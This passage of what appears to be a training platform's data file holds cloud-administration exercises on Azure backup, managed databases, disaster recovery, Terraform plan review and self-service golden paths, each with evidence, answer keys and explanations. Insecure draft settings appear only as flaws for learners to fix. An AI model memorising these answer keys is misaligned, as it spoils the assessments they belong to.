        prompt: "Which policy settings meet 'daily backup, 30 days kept'?",
        options: [
          { id: "a", label: "Schedule: daily, outside business hours. Retention: 30 days of daily points (the built-in DefaultPolicy already does this)." },
          { id: "b", label: "Schedule: weekly. Retention: 30 days." },
          { id: "c", label: "Schedule: daily. Retention: keep forever, to be safe." },
          { id: "d", label: "Schedule: daily at 09:00 so staff can watch it run. Retention: 1 day." },
        ],
        answer: "a",
        explanation:
          "Lesson 2: a policy is a schedule plus retention. Weekly cannot meet a one-day RPO, a retention that is too short fails the business, and keeping everything forever is billed storage nobody asked for.",
      },
      {
        id: "enable",
        kind: "order",
        lesson: 3,
        prompt: "Put the steps in order.",
        items: [
          { id: "restore", label: "Restore a recent recovery point to a test location and check it" },
          { id: "enable", label: "Enable backup for vm-files01 and vm-app01 with the policy" },
          { id: "now", label: "Run the first backup now and wait for the job to succeed" },
          { id: "vault", label: "Create the vault in UK South and set its redundancy" },
          { id: "policy", label: "Create or choose the backup policy" },
        ],
        answer: ["vault", "policy", "enable", "now", "restore"],
        explanation:
          "Lessons 2, 3 and 5: the vault and policy come first, then the VMs are attached, then the first backup runs. There is nothing to restore until a job has succeeded, so check the job result before testing.",
      },
      {
        id: "choice",
        kind: "table",
        lesson: 4,
        prompt: "Choose the smallest restore that fixes each problem.",
        columns: ["Problem", "Restore"],
        rows: [
          { id: "folder", label: "One finance folder was deleted", cells: [{ id: "folder", column: "Restore" }] },
          { id: "disks", label: "vm-app01's data disk is corrupt, but the VM itself is healthy", cells: [{ id: "disks", column: "Restore" }] },
          { id: "dead", label: "vm-files01 is gone and a copy is needed to compare with it", cells: [{ id: "dead", column: "Restore" }] },
        ],
        options: [
          { id: "file", label: "File recovery" },
          { id: "rdisk", label: "Restore disks, then attach them" },
          { id: "newvm", label: "Create a new VM from the recovery point" },
          { id: "cross", label: "Cross-region restore" },
        ],
        answer: { folder: "file", disks: "rdisk", dead: "newvm" },
        explanation:
          "Lesson 4: choose the smallest restore that solves the problem. File recovery copies single files out of a mounted recovery point, restoring disks recovers only the disks, and a new VM gives a separate copy without touching the original. Cross-region restore is for when the region is unavailable.",
      },
      {
        id: "safety",
        kind: "multi",
        lesson: 4,
        prompt: "How should the restore test be run? Choose all that apply.",
        options: [
          { id: "new", label: "Restore to a new name or a separate test resource group, not over production" },
          { id: "check", label: "Sign in and confirm the application starts and a known file from yesterday is present" },
          { id: "time", label: "Record the start time and the time the service worked" },
          { id: "clean", label: "Delete the restored test resources afterwards" },
          { id: "over", label: "Restore over the live server to make the test realistic" },
          { id: "leave", label: "Leave the test copy running in case it is needed" },
        ],
        answer: ["new", "check", "time", "clean"],
        explanation:
          "Lessons 4 and 5: restore somewhere safe so the copy cannot clash with production, prove the data is usable, time it, and clean up so the test does not keep costing money. Restoring over production before checking is a listed mistake.",
      },
      {
        id: "report",
        kind: "table",
        lesson: 5,
        prompt: "The test used a recovery point from 02:00. The request started at 09:10 and the file server worked again at 09:52. Fill in the report.",
        columns: ["Result", "Value"],
        rows: [
          { id: "rto", label: "Actual RTO", cells: [{ id: "rto", column: "Value" }] },
          { id: "rpo", label: "Actual RPO at 09:10", cells: [{ id: "rpo", column: "Value" }] },
          { id: "verdict", label: "Against Hannah's four-hour target", cells: [{ id: "verdict", column: "Value" }] },
        ],
        options: [
          { id: "m42", label: "42 minutes" },
          { id: "h7", label: "About 7 hours 10 minutes" },
          { id: "m52", label: "52 minutes" },
          { id: "within", label: "Within the target" },
          { id: "outside", label: "Outside the target" },
        ],
        answer: { rto: "m42", rpo: "h7", verdict: "within" },
        explanation:
          "Lesson 5: actual RTO runs from the request to a working service (09:10 to 09:52 is 42 minutes), and actual RPO is the age of the recovery point you restored (02:00 to 09:10 is about 7 hours, so a day of data is the worst case for a daily backup). 42 minutes is well inside four hours.",
      },
      {
        id: "protect",
        kind: "multi",
        lesson: 6,
        prompt: "Hannah also worries about ransomware that deletes backups with a stolen admin account. Which protections help? Choose all that apply.",
        options: [
          { id: "soft", label: "Keep soft delete on, so deleted backup data stays recoverable for a set time" },
          { id: "immutable", label: "Turn on an immutable vault, locking it only after retention has been agreed and tested" },
          { id: "mua", label: "Use multi-user authorization with a Resource Guard held by different owners" },
          { id: "rbac", label: "Let only a few people manage policies, and keep day-to-day administrators from deleting recovery points" },
          { id: "same", label: "Give every administrator permission to delete backups, so any of them can clean up" },
          { id: "lock", label: "Lock the vault immediately, before checking retention and costs" },
        ],
        answer: ["soft", "immutable", "mua", "rbac"],
        explanation:
          "Lesson 6: soft delete, immutability, a second approver and least privilege keep one stolen account from wiping the backups. A locked vault cannot be changed back, so lock it only after retention and costs are agreed.",
      },
    ],
  },
  {
    path: "cloud-administration",
    module: "managed-databases",
    slug: "move-the-database-to-a-managed-service",
    ticket: {
      id: "REQ-3039",
      title: "Move the Database to a Managed Service",
      priority: "Normal",
      from: "Marcus Webb, IT Manager",
      request:
        "Our order database runs on a SQL Server VM that someone has to patch every month, and last month's patch window overran. Is there a service that handles that for us? I need a recommendation I can take to the budget meeting: which service, how to size it, how it is backed up, and how we keep it off the internet.",
      requirements: [
        "Use the evidence on this page: Marcus's note, the current VM facts, the compatibility report and the proposed settings.",
        "Complete all six parts. A part counts only when your answer is correct; you can try again as often as you like.",
      ],
    },
    evidence: [
      {
        id: "note",
        title: "Marcus's note",
        kind: "email",
        body:
          "Subject: The database patching burden\n\nHi,\nThe orders database lives on a Windows Server VM with SQL Server. Every month we patch the OS and then the SQL engine, and we run our own backup job. The finance team wants to be able to undo a bad bulk update from up to two weeks ago. The data must not be reachable from the internet. Please tell me what a managed service would take off our plate and what we would still own.\nThanks, Marcus",
      },
      {
        id: "vm",
        title: "Current database VM facts",
        kind: "table",
        body:
          "Item | Today\nHosting | SQL Server on one Windows Server VM\nDatabases | 1 (orders)\nPeak CPU over the last 30 days | 22%\nPeak memory used | 9 GB of 32 GB\nData size | 60 GB\nVM size | 8 vCPU, 32 GB RAM\nBackups | Nightly job written by IT, kept 3 days\nPatching | OS and engine patched by IT each month",
      },
      {
        id: "compat",
        title: "Compatibility report for the orders database",
        kind: "log",
        body:
          "Assessment target: Azure SQL Database\n\nFindings\n  Cross-database queries ........ none found\n  SQL Server Agent jobs ......... 1 (nightly backup job only)\n  File system access (xp_cmdshell) none found\n  Linked servers ................ none found\n\nNo blocking issues found for a single database.",
      },
      {
        id: "proposal",
        title: "Proposed settings from the first draft",
        kind: "note",
        body:
          "Public network access: enabled\nFirewall rule: 0.0.0.0 - 255.255.255.255 (\"to make testing easy\")\nSQL admin password: stored in the deployment script\nPoint-in-time restore retention: 7 days (the default)\nSizing: copy the VM, 8 vCores",
      },
    ],
    parts: [
      {
        id: "owner",
        kind: "table",
        lesson: 1,
        prompt: "A managed database changes who does what. For each job, choose who is responsible once the orders database is on Azure SQL Database.",
        columns: ["Job", "Responsible"],
        rows: [
          { id: "patch", label: "Patching the operating system and the database engine", cells: [{ id: "patch-v", column: "Responsible" }] },
          { id: "users", label: "Deciding who can sign in and what they can read or change", cells: [{ id: "users-v", column: "Responsible" }] },
          { id: "queries", label: "Tuning slow queries and indexes", cells: [{ id: "queries-v", column: "Responsible" }] },
        ],
        options: [
          { id: "provider", label: "The cloud provider" },
          { id: "us", label: "Us (the customer)" },
          { id: "nobody", label: "Nobody; a managed database makes this job unnecessary" },
        ],
        answer: { "patch-v": "provider", "users-v": "us", "queries-v": "us" },
        explanation:
          "Lesson 1: with a managed database the provider patches the operating system and the engine, takes automated backups and provides built-in high availability. You still own the data, users and permissions, query performance, network access rules and cost.",
      },
      {
        id: "service",
        kind: "single",
        lesson: 1,
        prompt: "The compatibility report shows one database, no cross-database queries and no instance-level features. Which service fits best?",
        options: [
          { id: "sqldb", label: "Azure SQL Database, a single database" },
          { id: "mi", label: "Azure SQL Managed Instance, because the app needs nearly full SQL Server compatibility" },
          { id: "vm", label: "Keep SQL Server on a VM and patch it more carefully" },
          { id: "cosmos", label: "Azure Cosmos DB, because it scales" },
        ],
        answer: "sqldb",
        explanation:
          "Lesson 1: Azure SQL Database suits an application that needs one database only. Managed Instance is for lift-and-shift apps that need instance-level features, and moving a relational app to NoSQL needs a redesign, not a quick move.",
      },
      {
        id: "size",
        kind: "single",
        lesson: 2,
        prompt: "The first draft copies the VM and asks for 8 vCores. The VM facts show 22% peak CPU and 9 GB of memory used. What is the right way to choose the size?",
        options: [
          { id: "measure", label: "Start from the measured demand (CPU, memory, I/O) and choose a smaller General Purpose size, then resize later if needed" },
          { id: "copy", label: "Copy the VM size to be safe" },
          { id: "max", label: "Choose the largest tier so it never needs resizing" },
          { id: "guess", label: "Choose the smallest possible size and never look at metrics" },
        ],
        answer: "measure",
        explanation:
          "Lesson 2: start from measured demand and do not copy the VM size. Oversizing to be safe means paying for idle capacity, and both providers let you scale later, ideally in a quiet period because a resize can cause a short disconnect.",
      },
      {
        id: "restore",
        kind: "single",
        lesson: 4,
        prompt: "Finance wants to undo a bad bulk update from up to 14 days ago. The first draft keeps point-in-time restore at 7 days. What should the plan say?",
        options: [
          { id: "pitr14", label: "Set point-in-time restore retention to at least 14 days (the range is 1 to 35), and expect the restore to create a new database" },
          { id: "keep7", label: "Keep 7 days, because that is the maximum" },
          { id: "az", label: "Rely on zone redundancy, because every copy can be rolled back" },
          { id: "overwrite", label: "Restore over the live database so the app needs no change" },
        ],
        answer: "pitr14",
        explanation:
          "Lesson 4: point-in-time restore keeps backups for 1 to 35 days (7 by default), so raise it to cover 14 days. A restore never overwrites the original; it creates a new database that you check before switching the application. Zone redundancy and replicas are for availability, not backup.",
      },
      {
        id: "secure",
        kind: "multi",
        lesson: 5,
        prompt: "The first draft opens the database to every address and puts the admin password in a script. Choose all the changes that fix it.",
        options: [
          { id: "private", label: "Create a private endpoint and turn public network access off" },
          { id: "kv", label: "Keep any remaining secret in Azure Key Vault, and prefer Microsoft Entra authentication to a shared password" },
          { id: "tls", label: "Require encrypted (TLS) connections" },
          { id: "range", label: "Keep 0.0.0.0 to 255.255.255.255 open but rename the rule" },
          { id: "script", label: "Leave the password in the deployment script because the repository is private" },
        ],
        answer: ["private", "kv", "tls"],
        explanation:
          "Lesson 5: prefer private access with a private endpoint and public access off, use TLS, and keep secrets in Key Vault (or use Entra identities). An all-addresses firewall rule is never acceptable, and passwords do not belong in scripts or tickets.",
      },
      {
        id: "order",
        kind: "order",
        lesson: 1,
        prompt: "Put the migration plan in order.",
        items: [
          { id: "cutover", label: "Switch the application's connection string to the new database and retire the VM database" },
          { id: "secure", label: "Create the database with a private endpoint, public access off and retention set to 14 days" },
          { id: "assess", label: "Run the compatibility assessment on the current database" },
          { id: "test", label: "Test the application against the new database and test a point-in-time restore" },
          { id: "size", label: "Review a week of CPU, memory and I/O metrics and choose a size" },
        ],
        answer: ["assess", "size", "secure", "test", "cutover"],
        explanation:
          "Lessons 1, 2, 4 and 5: assess compatibility first so nothing blocks the move, choose the size from measured demand, create the database securely, prove the application and the restore work, and only then cut over and retire the old VM.",
      },
    ],
  },
  {
    path: "cloud-administration",
    module: "disaster-recovery-and-business-continuity",
    slug: "plan-recovery-for-the-order-system",
    ticket: {
      id: "REQ-3041",
      title: "Plan Recovery for the Order System",
      priority: "High",
      from: "Hannah Brooks, Operations Director",
      request:
        "If the region that hosts our order system fails, how fast are we back, and how much data do we lose? The business has agreed the figures in the attached note. I need a recovery design that meets them without paying for more than we need, and a test plan so we know it works before we ever need it.",
      requirements: [
        "Use the evidence on this page: Hannah's note, the dependency list, the replication options and the failover runbook draft.",
        "Complete all six parts. A part counts only when your answer is correct; you can try again as often as you like.",
      ],
    },
    evidence: [
      {
        id: "note",
        title: "Hannah's note",
        kind: "email",
        body:
          "Subject: Order system recovery targets\n\nHi,\nI sat down with Sales and Finance. If the order system is down we lose about 9,000 pounds of sales an hour, so more than four hours is not acceptable. They can re-key at most 15 minutes of orders by hand, no more. The intranet is different: it can be down for three days and lose a day of edits without anyone minding. Please design recovery to fit, and keep the cost sensible.\nThanks, Hannah",
      },
      {
        id: "deps",
        title: "What the order system depends on",
        kind: "table",
        body:
          "System | Runs on | Needs\nOrder system web tier | 2 VMs | App tier, DNS name\nOrder system app tier | 2 VMs | SQL database, Entra ID\nOrder database | Azure SQL Database | Network path from the app tier\nIntranet | 1 VM | File share\nCurrent backups | Nightly VM backup, kept in the same region",
      },
      {
        id: "options",
        title: "Recovery strategies priced by the finance team (standing monthly cost, example figures)",
        kind: "table",
        body:
          "Strategy | Typical RPO | Typical RTO | Standing cost\nBackup and restore in another region | Hours | Hours to days | Low\nPilot light | Minutes | Under a few hours | Medium\nWarm standby | Minutes | Minutes to an hour | High\nActive-active | Near zero | Near zero | Highest",
      },
      {
        id: "runbook",
        title: "Draft failover steps found on the old file server",
        kind: "note",
        body:
          "1. Start the web servers\n2. Start the app servers\n3. Start the database\n4. Change DNS\n5. Tell users\n(The runbook is stored only on the file server in the primary region.)",
      },
    ],
    parts: [
      {
        id: "targets",
        kind: "table",
        lesson: 1,
        prompt: "Turn Hannah's note into recovery targets. For each requirement, choose the right term.",
        columns: ["Requirement", "Target"],
        rows: [
          { id: "t-hours", label: "The order system must be back within four hours", cells: [{ id: "t-hours-v", column: "Target" }] },
          { id: "t-data", label: "No more than 15 minutes of orders may be lost", cells: [{ id: "t-data-v", column: "Target" }] },
          { id: "t-group", label: "Orders are critical, the intranet is normal; each group gets its own targets", cells: [{ id: "t-group-v", column: "Target" }] },
        ],
        options: [
          { id: "rto", label: "RTO (recovery time objective)" },
          { id: "rpo", label: "RPO (recovery point objective)" },
          { id: "tier", label: "Tiers" },
        ],
        answer: { "t-hours-v": "rto", "t-data-v": "rpo", "t-group-v": "tier" },
        explanation:
          "Lesson 1: RTO is the longest you can be down and RPO is the most data you can lose, measured in time. Systems are sorted into tiers so that only the critical ones pay for the tightest targets.",
      },
      {
        id: "backup-check",
        kind: "single",
        lesson: 1,
        prompt: "The only backup of the order system is a nightly VM backup kept in the same region. Against the targets, what is the problem?",
        options: [
          { id: "rpo", label: "A nightly backup cannot meet a 15-minute RPO, and a backup in the same region is lost with the region" },
          { id: "fine", label: "Nothing, because backups meet any RPO if they exist" },
          { id: "rto", label: "Only the RTO is affected; the RPO is met by the nightly job" },
          { id: "tier", label: "Backups are only for the intranet tier" },
        ],
        answer: "rpo",
        explanation:
          "Lesson 1: check the current backups against the RPO. A nightly backup cannot meet a 15-minute RPO. Lesson 2 adds that backups must be kept in another region to survive the loss of a region.",
      },
      {
        id: "strategy",
        kind: "single",
        lesson: 2,
        prompt: "Which design meets an RPO of 15 minutes and an RTO of 4 hours without paying for more than is needed?",
        options: [
          { id: "pilot", label: "Pilot light or warm standby in a second region, with the database replicated continuously" },
          { id: "backup", label: "Backup and restore in another region, because it is the cheapest" },
          { id: "active", label: "Active-active in two regions, because it is the safest" },
          { id: "zone", label: "A second availability zone in the same region" },
        ],
        answer: "pilot",
        explanation:
          "Lesson 2: choose the cheapest strategy that meets the targets. Backup and restore takes hours to days and loses hours of data, active-active is probably more than needed, and a second zone does not protect against the loss of a region.",
      },
      {
        id: "replicate",
        kind: "table",
        lesson: 2,
        prompt: "Choose what keeps each part of the order system available in the second region.",
        columns: ["Part", "Replication"],
        rows: [
          { id: "r-db", label: "The Azure SQL order database (data)", cells: [{ id: "r-db-v", column: "Replication" }] },
          { id: "r-vm", label: "The web and app tier VMs (servers)", cells: [{ id: "r-vm-v", column: "Replication" }] },
          { id: "r-dns", label: "Sending users to the recovery site (traffic)", cells: [{ id: "r-dns-v", column: "Replication" }] },
        ],
        options: [
          { id: "fog", label: "An Azure SQL failover group to a secondary region" },
          { id: "asr", label: "Azure Site Recovery replication to the target region" },
          { id: "tm", label: "DNS failover routing through Azure Traffic Manager or Azure Front Door" },
        ],
        answer: { "r-db-v": "fog", "r-vm-v": "asr", "r-dns-v": "tm" },
        explanation:
          "Lessons 2 and 3: data uses the service's own replication (such as a failover group), servers use VM replication such as Azure Site Recovery, and traffic is moved by DNS or a global load balancer.",
      },
      {
        id: "failover-order",
        kind: "order",
        lesson: 4,
        prompt: "The draft runbook starts the web servers first. Put a correct failover in order.",
        items: [
          { id: "dns", label: "Switch DNS or the traffic manager endpoint to the recovery site" },
          { id: "declare", label: "Record who declared the disaster and when" },
          { id: "reprotect", label: "Commit the failover and re-protect in the reverse direction" },
          { id: "check", label: "Check the application with a known test transaction" },
          { id: "start", label: "Run the recovery plan in order: database, then app servers, then web servers" },
          { id: "tell", label: "Tell users, and plan the failback for a quiet time" },
        ],
        answer: ["declare", "start", "check", "dns", "reprotect", "tell"],
        explanation:
          "Lesson 4: record the declaration, run the recovery plan with the database first, check the application, then move traffic, commit and re-protect so the new site is replicated back, and tell users. The runbook must also be kept somewhere that survives the loss of the primary region.",
      },
      {
        id: "test",
        kind: "multi",
        lesson: 5,
        prompt: "Choose everything the test plan should include.",
        options: [
          { id: "isolated", label: "A test failover in an isolated network while production keeps running" },
          { id: "measure", label: "Recording the actual RTO and RPO against the 4 hour and 15 minute targets" },
          { id: "cleanup", label: "Deleting the test resources afterwards and assigning each finding an owner and a date" },
          { id: "prod", label: "Running the test against live customer data and users, with no rehearsal" },
          { id: "once", label: "Testing once and treating the result as proof for years" },
        ],
        answer: ["isolated", "measure", "cleanup"],
        explanation:
          "Lesson 5: a test failover starts copies in an isolated network, results are measured against the targets, test resources are deleted, and every fix gets an owner and a date. Tests are repeated regularly and after big changes, and must not touch production users.",
      },
    ],
  },
  {
    path: "cloud-administration",
    module: "terraform-fundamentals",
    slug: "deploy-a-network-with-terraform",
    ticket: {
      id: "REQ-3046",
      title: "Deploy a Network with Terraform",
      priority: "Normal",
      from: "Marcus Webb, IT Manager",
      request:
        "We want to build networks the same way every time. Our developers use Terraform. Can you do the same? Review the configuration and the plan below, and tell me what is safe to apply and how the team should keep the state.",
      requirements: [
        "Use the evidence on this page: Marcus's note, the configuration, the plan output and the state settings.",
        "Complete all six parts. A part counts only when your answer is correct; you can try again as often as you like.",
      ],
    },
    evidence: [
      {
        id: "note",
        title: "Marcus's note",
        kind: "email",
        body:
          "Subject: Same network, every time\n\nHi,\nThe developers build their test networks with Terraform and I want ours to match. Two of us will work on the same configuration. Last week someone pasted the subscription ID and a storage key straight into main.tf and it nearly went into Git. I would like a plan I can read before anything is built, and I do not want anyone to be able to wipe the network by accident.\nThanks, Marcus",
      },
      {
        id: "config",
        title: "main.tf (draft)",
        kind: "note",
        body:
          "terraform {\n  required_providers {\n    azurerm = {\n      source = \"hashicorp/azurerm\"\n    }\n  }\n}\n\nprovider \"azurerm\" {\n  features {}\n  subscription_id = \"00000000-0000-0000-0000-000000000000\"\n}\n\nresource \"azurerm_resource_group\" \"main\" {\n  name     = \"rg-net-test\"\n  location = \"uksouth\"\n}\n\nresource \"azurerm_virtual_network\" \"main\" {\n  name                = \"vnet-test\"\n  location            = azurerm_resource_group.main.location\n  resource_group_name = azurerm_resource_group.main.name\n  address_space       = [\"10.20.0.0/16\"]\n}",
      },
      {
        id: "plan",
        title: "terraform plan output",
        kind: "log",
        body:
          "$ terraform plan -out=tfplan\n\nTerraform will perform the following actions:\n\n  # azurerm_resource_group.main will be created\n  + resource \"azurerm_resource_group\" \"main\" { ... }\n\n  # azurerm_virtual_network.main will be created\n  + resource \"azurerm_virtual_network\" \"main\" { ... }\n\n  # azurerm_virtual_network.old must be replaced\n-/+ resource \"azurerm_virtual_network\" \"old\" {\n      ~ address_space = [\"10.10.0.0/16\"] -> [\"10.30.0.0/16\"] # forces replacement\n    }\n\nPlan: 3 to add, 0 to change, 1 to destroy.",
      },
      {
        id: "state",
        title: "How state is kept today",
        kind: "table",
        body:
          "Item | Today\nBackend | None configured: terraform.tfstate sits in Marcus's project folder\nGit | The folder is in Git; .gitignore is empty\nPeople applying | Two\nBackend storage | Not created yet",
      },
    ],
    parts: [
      {
        id: "secrets",
        kind: "single",
        lesson: 2,
        prompt: "The subscription ID is written into provider \"azurerm\" in main.tf. What should the team do?",
        options: [
          { id: "a", label: "Move it to a variable (or the Azure CLI login) so no ID or credential is written in the files that go to Git." },
          { id: "b", label: "Leave it: a subscription ID is not secret enough to matter, and storage keys can go in the file too." },
          { id: "c", label: "Rename the provider block so the ID is harder to find." },
          { id: "d", label: "Commit it now and remove it from Git history later." },
        ],
        answer: "a",
        explanation:
          "Lesson 2: authenticate through the Azure CLI, a service principal or a managed identity, never with credentials written in the files, and pass values such as the subscription ID in as variables. Keys and secrets must never be in .tf files that go to Git.",
      },
      {
        id: "pin",
        kind: "single",
        lesson: 2,
        prompt: "The required_providers block has no version for azurerm. What is the risk and the fix?",
        options: [
          { id: "a", label: "A new provider release can change behaviour under you; add a version constraint such as ~> 4.0 and run terraform init." },
          { id: "b", label: "There is no risk: terraform init always installs the version that was used last time." },
          { id: "c", label: "The configuration will not validate until a version is added." },
          { id: "d", label: "The risk is only cosmetic: the plan will be slower." },
        ],
        answer: "a",
        explanation:
          "Lesson 2: pin the provider version so a new release does not change behaviour under you. The constraint belongs in required_providers, and terraform init downloads the provider that matches it.",
      },
      {
        id: "workflow",
        kind: "order",
        lesson: 4,
        prompt: "Put the commands in the order the team should run them to deploy the reviewed network.",
        items: [
          { id: "apply", label: "terraform apply tfplan" },
          { id: "plan", label: "terraform plan -out=tfplan" },
          { id: "validate", label: "terraform validate" },
          { id: "init", label: "terraform init" },
          { id: "review", label: "Read the plan in a pull request and agree it" },
        ],
        answer: ["init", "validate", "plan", "review", "apply"],
        explanation:
          "Lesson 4: init prepares the folder and downloads the providers, validate checks the files, plan -out saves exactly what was reviewed, a person reads it, and apply runs that saved file so what ran is what was reviewed.",
      },
      {
        id: "plan-read",
        kind: "table",
        lesson: 4,
        prompt: "Read the plan. What does Terraform do to each resource? Pick the action.",
        columns: ["Action"],
        rows: [
          { id: "r1", label: "azurerm_resource_group.main", cells: [{ id: "r1c1", column: "Action" }] },
          { id: "r2", label: "azurerm_virtual_network.main", cells: [{ id: "r2c1", column: "Action" }] },
          { id: "r3", label: "azurerm_virtual_network.old", cells: [{ id: "r3c1", column: "Action" }] },
        ],
        options: [
          { id: "create", label: "Create (+)" },
          { id: "change", label: "Change in place (~)" },
          { id: "replace", label: "Replace: destroy then create (-/+)" },
          { id: "nothing", label: "No change" },
        ],
        answer: { r3c1: "replace", r1c1: "create", r2c1: "create" },
        explanation:
          "Lesson 4: + creates, ~ changes in place, and -/+ replaces. The address space change on the old network forces a replacement, which can mean downtime or lost resources attached to it.",
      },
      {
        id: "old-vnet",
        kind: "single",
        lesson: 4,
        prompt: "Nobody on the team meant to touch vnet \"old\". What should happen before anyone applies?",
        options: [
          { id: "a", label: "Do not apply. Find out why the plan wants to replace it (a code change or drift), and apply only when every listed change is intended." },
          { id: "b", label: "Type yes: Terraform only does what is safe." },
          { id: "c", label: "Run terraform destroy to start clean." },
          { id: "d", label: "Delete terraform.tfstate so the plan stops listing it." },
        ],
        answer: "a",
        explanation:
          "Lesson 4: only change resources the plan lists, and if the plan wants to change something you did not touch, find out why before applying. Deleting state makes Terraform forget what it built, and destroy removes everything it manages.",
      },
      {
        id: "state-fix",
        kind: "multi",
        lesson: 6,
        prompt: "Two people will apply from the same configuration. Which changes make the state safe to share? Choose all that apply.",
        options: [
          { id: "backend", label: "Create a storage account and container outside this configuration, then add an azurerm backend that points at it" },
          { id: "aad", label: "Turn on blob versioning and restrict access to the people and pipelines that deploy, preferring Entra ID authentication over account keys" },
          { id: "ignore", label: "Add terraform.tfstate and .terraform/ to .gitignore and keep them out of Git" },
          { id: "nolock", label: "Run apply with -lock=false so the two people never block each other" },
          { id: "email", label: "Email the state file to the other person before each apply" },
        ],
        answer: ["backend", "aad", "ignore"],
        explanation:
          "Lessons 3 and 6: remote state in a private, versioned store gives everyone the same state, and the backend locks with a blob lease so two applies cannot collide. Create the backend storage first, because Terraform cannot store state in a place it has not built. State can contain secrets, so never commit or email it, and never use -lock=false to get past a lock.",
      },
    ],
  },
  {
    path: "cloud-administration",
    module: "platform-engineering-and-self-service",
    slug: "build-a-golden-path-for-new-services",
    ticket: {
      id: "REQ-3073",
      title: "Build a Golden Path for New Services",
      priority: "Normal",
      from: "Priya Nair, Head of Engineering",
      request:
        "Developers wait days for a new environment and the cloud team is buried in tickets. Design a golden path that gives a developer a compliant environment on request, and tell me how we will know it worked.",
      requirements: [
        "Use the evidence on this page: Priya's note, the ticket queue, the draft template and the scorecard.",
        "Complete all seven parts. A part counts only when your answer is correct; you can try again as often as you like.",
      ],
    },
    evidence: [
      {
        id: "note",
        title: "Priya's note",
        kind: "email",
        body:
          "Subject: Environments take too long\n\nHi,\nA developer on the orders team told me a new dev environment took four days last month, and each one is built a little differently. The cloud team says it has no time to do anything else. I want something developers can use without waiting for us, but I do not want a free-for-all: everything must stay private, tagged, inside budget and in an approved region.\nThanks, Priya",
      },
      {
        id: "queue",
        title: "Cloud team ticket queue, last four weeks",
        kind: "table",
        body:
          "Request type | Tickets | Typical wait\nNew dev environment | 46 | 4 days\nExtra access to a resource group | 21 | 1 day\nProduction firewall change | 6 | 3 days\nNew storage account (standard settings) | 18 | 2 days\nOne-off migration question | 4 | 1 day",
      },
      {
        id: "draft",
        title: "Draft template (first version)",
        kind: "log",
        body:
          "// main.bicep parameters\nparam serviceName string\nparam owner string\nparam sku string\nparam location string\nparam vnetId string\nparam subnetPrefix string\nparam logWorkspaceId string\nparam tlsVersion string\nparam publicNetworkAccess string\nparam tagCostCentre string\nparam tagEnvironment string\nparam tagExpires string\n// ... 48 more parameters",
      },
      {
        id: "scorecard",
        title: "Platform scorecard, first month",
        kind: "table",
        body:
          "Measure | Before | Now\nTime to a new dev environment | 4 days | 25 minutes\nServices on a golden path | 10% | 55%\nSelf-service workflow success rate | - | 94%\nPlatform-related tickets per week | 42 | 15\nDeployments per developer per week (ranked per person, bonus planned) | 3 | 7",
      },
    ],
    parts: [
      {
        id: "start",
        kind: "single",
        lesson: 1,
        prompt: "The team could build a full portal, a plugin library and a dozen templates. Which first step fits what a platform team should do?",
        options: [
          { id: "a", label: "Start with the one or two things that slow developers most, using the queue numbers (new dev environments), build those well and grow from evidence." },
          { id: "b", label: "Build everything the team finds interesting first, then announce it." },
          { id: "c", label: "Make the platform team the approver of every request so quality stays high." },
          { id: "d", label: "Force all teams onto the platform immediately with no exceptions." },
        ],
        answer: "a",
        explanation:
          "Lesson 1: start with the thinnest viable platform, the pain that slows developers most, and treat the platform as a product for internal customers. A gatekeeper team and a forced rollout both push teams to work around the platform.",
      },
      {
        id: "candidates",
        kind: "multi",
        lesson: 1,
        prompt: "Which requests in the queue are the best first candidates for self-service? Choose all that apply.",
        options: [
          { id: "env", label: "New dev environment (46 tickets, repeated and predictable)" },
          { id: "storage", label: "New storage account with standard settings (18 tickets, repeated and predictable)" },
          { id: "firewall", label: "Production firewall change (6 tickets, risky and varied)" },
          { id: "question", label: "One-off migration question (4 tickets, never the same twice)" },
        ],
        answer: ["env", "storage"],
        explanation:
          "Lesson 1: requests that are repeated and predictable are the first candidates to turn into self-service. Risky production changes and one-off questions stay with a person.",
      },
      {
        id: "template",
        kind: "single",
        lesson: 2,
        prompt: "The draft template has sixty parameters, including subnet prefixes and TLS versions. How should it change?",
        options: [
          { id: "a", label: "Ask the developer only for a name, a size (small, medium, large) and an owner, and map the size to the right SKU inside the template; the standards are built in." },
          { id: "b", label: "Keep every parameter so developers have full control." },
          { id: "c", label: "Remove the template and give developers the Contributor role on the subscription." },
          { id: "d", label: "Document the sixty parameters in a wiki page instead." },
        ],
        answer: "a",
        explanation:
          "Lesson 2: a golden path is opinionated, with sensible defaults and few choices. The platform maps small, medium or large to a SKU and encodes private networking, tags and diagnostics itself.",
      },
      {
        id: "versioning",
        kind: "table",
        lesson: 2,
        prompt: "Match each practice to the problem it prevents.",
        columns: ["Practice", "Problem it prevents"],
        rows: [
          { id: "version", label: "Publish the template as a versioned template spec (1.0.0, 1.1.0) with a changelog", cells: [{ id: "version", column: "Problem it prevents" }] },
          { id: "test", label: "Deploy the template to a test subscription in a pipeline before publishing a new version", cells: [{ id: "test", column: "Problem it prevents" }] },
          { id: "escape", label: "Document a way to step off the path, with extra review", cells: [{ id: "escape", column: "Problem it prevents" }] },
        ],
        options: [
          { id: "silent", label: "One change silently altering every environment built from it" },
          { id: "broken", label: "Publishing a template that was never deployed and does not work" },
          { id: "shadow", label: "Teams building outside the platform (shadow IT) when the path cannot meet a real need" },
          { id: "cost", label: "Development environments never being deleted" },
        ],
        answer: { version: "silent", test: "broken", escape: "shadow" },
        explanation:
          "Lesson 2: version templates so a change does not surprise every team, test them like software before publishing, and keep the path opinionated but escapable, with policy still applying off the path.",
      },
      {
        id: "flow",
        kind: "order",
        lesson: 3,
        prompt: "Put the self-service request flow in order.",
        items: [
          { id: "report", label: "Report back with links, access details, owner and expiry" },
          { id: "provision", label: "Provision the environment with the golden-path template" },
          { id: "ask", label: "The developer asks through a form, a pull request or a button" },
          { id: "check", label: "The platform checks the request: policy, quota, cost limit, approval only if risky" },
        ],
        answer: ["ask", "check", "provision", "report"],
        explanation:
          "Lesson 3: the developer asks, the platform checks, then provisions with the template, then reports back. Most requests should need no manual approval.",
      },
      {
        id: "safety",
        kind: "multi",
        lesson: 3,
        prompt: "Which design choices keep the self-service workflow safe and affordable? Choose all that apply.",
        options: [
          { id: "oidc", label: "The pipeline signs in with workload identity federation (OIDC), not a stored secret, with permission only for the target scope." },
          { id: "ttl", label: "Each environment gets an owner tag and an expiry (time to live), with a scheduled clean-up and a budget alert." },
          { id: "input", label: "Workflow inputs are passed as environment variables and checked against a naming pattern, not pasted into the script." },
          { id: "owner", label: "The pipeline runs as an identity with Owner on the whole subscription so it never fails." },
          { id: "forever", label: "Environments stay until someone remembers to delete them." },
        ],
